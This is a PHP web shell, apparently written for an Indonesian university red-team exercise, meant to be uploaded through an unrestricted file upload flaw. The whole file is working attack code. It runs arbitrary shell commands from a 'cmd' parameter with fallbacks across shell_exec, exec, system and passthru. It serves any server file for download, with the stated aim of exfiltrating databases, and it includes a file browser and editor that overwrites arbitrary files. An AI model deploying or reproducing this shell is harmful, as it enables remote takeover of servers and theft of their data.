<?php
/**
 * Mini Web Shell — Red Team 2
 * Payload untuk simulasi Unrestricted File Upload Attack
 * 
 * Usage:
 *   GET  /uploads/webshell.php?cmd=whoami
 *   POST /uploads/webshell.php  (body: cmd=ls -la)
 * 
 * Hanya untuk keperluan akademik — Asesmen 3 KPL Tim 2
 */

// Enable all error reporting
error_reporting(E_ALL);
ini_set('display_errors', 1);

// ============================================================
// SIMPLE COMMAND EXECUTION
// ============================================================
$cmd = '';

if (isset($_GET['cmd'])) {
    $cmd = $_GET['cmd'];
} elseif (isset($_POST['cmd'])) {
    $cmd = $_POST['cmd'];
}

// Kalau ada perintah, eksekusi
if ($cmd) {
    echo "<pre style='background:#000;color:#0f0;padding:12px;font-family:monospace;font-size:13px;'>";
    echo "┌──(Red Team 2㉿webshell)-[~]\n";
    echo "└─\$ " . htmlspecialchars($cmd) . "\n\n";

    // Eksekusi command
    if (function_exists('shell_exec')) {
        $output = shell_exec($cmd . ' 2>&1');
    } elseif (function_exists('exec')) {
        exec($cmd . ' 2>&1', $outputArr);
        $output = implode("\n", $outputArr);
    } elseif (function_exists('system')) {
        ob_start();
        system($cmd . ' 2>&1');
        $output = ob_get_clean();
    } elseif (function_exists('passthru')) {
        ob_start();
        passthru($cmd . ' 2>&1');
        $output = ob_get_clean();
    } else {
        $output = "[!] No execution function available on this server.";
    }

    echo htmlspecialchars($output);
    echo "</pre>";
    exit;
}

// ============================================================
// DOWNLOAD FILE (raw output) — untuk team exfiltrasi database!
// ============================================================
if (isset($_GET['download'])) {
    $dlFile = $_GET['download'];
    if (file_exists($dlFile)) {
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . basename($dlFile) . '"');
        header('Content-Length: ' . filesize($dlFile));
        readfile($dlFile);
        exit;
    } else {
        http_response_code(404);
        echo "[-] File not found: " . htmlspecialchars($dlFile);
        exit;
    }
}

// ============================================================
// READ FILE (raw output in pre) — alternatif download
// ============================================================
if (isset($_GET['read'])) {
    $readFile = $_GET['read'];
    if (file_exists($readFile)) {
        header('Content-Type: application/octet-stream');
        header('Content-Length: ' . filesize($readFile));
        readfile($readFile);
        exit;
    } else {
        http_response_code(404);
        echo "[-] File not found: " . htmlspecialchars($readFile);
        exit;
    }
}

// ============================================================
// FILE MANAGER — kalau gak ada cmd, tampilkan file manager
// ============================================================
$action = $_GET['action'] ?? '';
$file   = $_GET['file'] ?? '';

// --- OVERWRITE FILE ---
if ($action === 'overwrite' && $file && $_SERVER['REQUEST_METHOD'] === 'POST') {
    $content = $_POST['content'] ?? '';
    if (file_put_contents($file, $content) !== false) {
        echo "<pre style='color:#0f0;'>[+] File <b>" . htmlspecialchars($file) . "</b> overwritten successfully.</pre>";
    } else {
        echo "<pre style='color:#f00;'>[-] Failed to overwrite " . htmlspecialchars($file) . "</pre>";
    }
    exit;
}

// --- LIST DIRECTORY ---
$dir = $_GET['dir'] ?? getcwd();
$dir = realpath($dir) ?: getcwd();

echo "<!DOCTYPE html><html lang='en'><head>
<meta charset='UTF-8'><meta name='viewport' content='width=device-width,initial-scale=1.0'>
<title>Web Shell - Red Team 2</title>
<style>
  *{margin:0;padding:0;box-sizing:border-box;}
  body{background:#0a0a0a;color:#0f0;font-family:'Courier New',monospace;padding:16px;}
  h1{font-size:16px;margin-bottom:12px;color:#f00;text-shadow:0 0 10px #f00;}
  .bar{display:flex;gap:8px;margin-bottom:12px;flex-wrap:wrap;}
  .bar input[type=text]{flex:1;min-width:200px;background:#111;border:1px solid #0f0;color:#0f0;padding:8px 10px;font-family:monospace;font-size:13px;}
  .bar input[type=text]:focus{outline:none;border-color:#f00;box-shadow:0 0 8px #f00;}
  .bar button,.bar input[type=submit]{background:#0a0a0a;border:1px solid #0f0;color:#0f0;padding:8px 14px;cursor:pointer;font-family:monospace;font-size:12px;}
  .bar button:hover{background:#0f0;color:#000;}
  pre{background:#111;padding:12px;border:1px solid #333;font-size:12px;overflow-x:auto;max-height:300px;}
  .file-list{list-style:none;margin-top:8px;}
  .file-list li{padding:3px 0;border-bottom:1px solid #1a1a1a;font-size:12px;}
  .file-list a{color:#0f0;text-decoration:none;}
  .file-list a:hover{color:#f00;text-shadow:0 0 8px #f00;}
  .dir{color:#0ff !important;}
  hr{border-color:#1a1a1a;margin:12px 0;}
  textarea{width:100%;min-height:200px;background:#111;border:1px solid #0f0;color:#0f0;padding:10px;font-family:monospace;font-size:12px;}
  textarea:focus{outline:none;border-color:#f00;box-shadow:0 0 8px #f00;}
  .danger{color:#f00;text-shadow:0 0 6px #f00;font-weight:bold;}
</style></head><body>
<h1>⚡ RED TEAM 2 — WEB SHELL ⚡</h1>";

// Command execution bar
echo "<form class='bar'>
  <span style='color:#0ff;align-self:center;'>\$</span>
  <input type='text' name='cmd' placeholder='e.g. ls -la /var/www' autofocus />
  <button type='submit'>Execute</button>
</form>";

echo "<pre>" . htmlspecialchars("┌──(Red Team 2㉿webshell)-[" . $dir . "]\n└─\$ _") . "</pre>";

// File browser
echo "<hr><div style='font-size:13px;margin-bottom:8px;'>📂 <b style='color:#0ff;'>" . htmlspecialchars($dir) . "</b></div>";

$items = scandir($dir);
echo "<ul class='file-list'>";
foreach ($items as $item) {
    if ($item === '.') continue;
    $fullPath = $dir . DIRECTORY_SEPARATOR . $item;
    $isDir = is_dir($fullPath);
    $class = $isDir ? 'dir' : '';
    $icon = $isDir ? '📁' : '📄';
    $link = '?dir=' . urlencode($fullPath);
    if (!$isDir) {
        $link = '?action=edit&file=' . urlencode($fullPath) . '&dir=' . urlencode($dir);
    }
    echo "<li>{$icon} <a class='{$class}' href='{$link}'>" . htmlspecialchars($item) . ($isDir ? '/' : '') . "</a> <span style='color:#555;'>" . ($isDir ? '' : human_filesize(filesize($fullPath))) . "</span></li>";
}
echo "</ul>";

// File editor
if ($action === 'edit' && $file && file_exists($file)) {
    $content = file_get_contents($file);
    echo "<hr><div style='font-size:13px;margin-bottom:8px;'>✏️ Editing: <b style='color:#f00;'>" . htmlspecialchars($file) . "</b></div>";
    echo "<form method='POST' action='?action=overwrite&file=" . urlencode($file) . "'>";
    echo "<textarea name='content'>" . htmlspecialchars($content) . "</textarea>";
    echo "<div style='margin-top:8px;display:flex;gap:8px;'>";
    echo "<button type='submit'>💾 Save & Overwrite</button>";
    echo "<a href='?dir=" . urlencode(dirname($file)) . "'><button type='button'>Cancel</button></a>";
    echo "</div></form>";
}

echo "<hr><div style='font-size:10px;color:#555;'>Red Team 2 — Asesmen 3 KPL | " . php_uname() . " | PHP " . phpversion() . "</div>";
echo "</body></html>";

// Helper
function human_filesize($bytes, $dec = 2) {
    $size = ['B','KB','MB','GB'];
    $factor = floor((strlen($bytes) - 1) / 3);
    return sprintf("%.{$dec}f", $bytes / pow(1024, $factor)) . ' ' . $size[$factor];
}
